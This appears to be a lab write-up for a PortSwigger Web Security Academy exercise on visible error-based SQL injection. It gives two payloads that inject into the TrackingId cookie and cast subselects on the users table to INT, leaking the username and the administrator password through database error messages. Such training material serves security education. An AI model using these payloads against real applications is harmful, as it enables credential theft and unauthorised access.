---
title: "Error-Based SQL Injection | PortSwigger"
description: >-
  Error-Based SQL Injection notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Error-Based SQL Injection

### Visible Error-based SQL Injection

{% embed URL="https://portswigger.net/web-security/SQL-injection/blind/lab-SQL-injection-visible-error-based" %}

**Short context:** the application concatenates the value of the `TrackingId` cookie in an SQL query. By causing a ** conversion error / function** on the contents of a column (username/password), some DBMSs return an error message containing the value — this message becomes an exfiltration string. Objective: To retrieve the `administrator` password and then log in.

<figure><img src="../../.gitbook/assets/{93D2F128-FB70-40AD-ACD0-D62D7572E3A4}.png" alt=""><figcaption></figcaption></figure>

```sql
' or 1=cast((select username from users limit 1)as INT)-- -
```

<figure><img src="../../.gitbook/assets/{E2BED03E-7B3A-4D54-B628-4A75A6B04449}.png" alt=""><figcaption></figcaption></figure>

```sql
' or 1=cast((select password from users limit 1)as INT)-- -
```

<figure><img src="../../.gitbook/assets/{C7AD0B0B-CDBF-4F4D-BF34-1AE90B112919}.png" alt=""><figcaption></figcaption></figure>
